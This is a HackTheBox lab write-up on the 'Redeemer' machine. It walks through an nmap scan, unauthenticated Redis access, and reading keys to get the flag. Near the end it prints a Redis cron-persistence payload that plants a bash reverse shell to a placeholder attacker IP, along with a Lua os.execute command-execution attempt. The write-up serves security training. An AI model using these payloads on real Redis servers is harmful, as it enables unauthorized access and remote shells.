# REDEEMER
Platform: HacktheBox - Starting Point
Machine: Redeemer
Date: 19/12/2026

## Port Scanning and Enumeration

Using nmap to see what ports are open.
Command:

```nmap -sS -n -Pn -p- --min-rate 5000 --max-retries 1 --open {ip}```

// this performs a fast scan for all the available ports

![image](nmap_scan.png)

Redis version ```5.0.7``` is running on its default port  ```6379```.

## RESEARCH

#### What is Redis?
Redis is open-source  in-memory database store that can be used as a database , cache , message boker and streaming engine.
Its widely adopted due to its sub-millisecond response times,rich data-structures and versatility across use cases from caching to real-time analytics.

####  Why is it a target for hackers?

Due to its widespread use, the number of attacks towards redis has grown:

 - It can be infected by malware
 - It could be storing Personally identifiable information
 - It has low security by defaults

 ####  Common Redis misconfigurations

 1. No authentication
 2. Weak Password
 3. Exposed to the internet (bind 0.0.0.0)
 4. Protected mode disabled
 5. CONFIG command accessible
 6. Lua scripting enabled
 7. Module loading allowed
 8. No SSL/TLS encryption
 9. Writable directories accessible
 10. No firewall restrictions
 11. Default port (6379) exposed

## ENUMERATION
Back to our target lets test first is our system is accessible without authentication at all.

Command:

```redis-cli -h {ip} -p 6379```

And boom!  we are inside:


![login](login.png)


#### What can we find?

##### Objectives
 1.  TEST IF LUA SCRIPTING IS ALLOWED
 - Whoami, check callback to your system for a shell, try adding persistence via ssh keys , cron job persistence -- error that didn't work
 ```#Execute Lua script > EVAL "return os.execute('whoami')" 0```

![alt text](whoami.png)
2.  READ KEYS
command:
```KEYS *``` and ```GET  {key}```

![alt text](flag.png)

3. PASSWORD HASH EXTRACTION
- didn't work , permissions denied


4.  BASH SCRIPTS FOR PERSISTENCE(cron jobs)
-  doesn't allow access

```> flushall > set cron "\n\n*/1 * * * * bash -i >& /dev/tcp/attacker-ip/4444 0>&1\n\n" > config set dbfilename root > config set dir /var/spool/cron/crontabs > save```

![alt text](permission.png)

> Finally accomplishing the objective !

![alt text](final.png)
